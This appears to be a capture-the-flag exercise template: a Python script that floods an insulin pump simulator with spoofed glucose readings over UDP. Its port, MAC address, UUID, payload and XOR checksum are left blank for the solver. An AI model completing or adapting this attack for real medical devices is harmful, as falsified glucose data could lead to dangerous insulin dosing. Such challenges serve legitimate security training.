#The goal is to spike the glucose levels of the insulin pump
#This challenge can be solved by filling each empty variable with the correct input

import socket
import time

PUMP_IP = "insulin-pump-simulator"
PUMP_PORT = 

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

mac_address = []
gatt_uuid = []
data_payload = []

packet_body = bytearray(mac_address + gatt_uuid + data_payload)

#Hint: this is a XOR checksum
checksum = 

ble_frame = packet_body + bytearray([checksum])

print(f"[Level 2] Sustained attack started on {PUMP_IP}:{PUMP_PORT}...")
print(f"[Level 2] Packet includes checksum: 0x{checksum:02X}")
print(f"[Level 2] Full frame ({len(ble_frame)} bytes): {ble_frame.hex()}")

try:
    while True:
        sock.sendto(ble_frame, (PUMP_IP, PUMP_PORT))
        print(f"[Level 2] Sent spoofed glucose: {data_payload[0]} mg/dL")
        time.sleep(5)
except KeyboardInterrupt:
    print("\n[Level 2] Attack stopped")
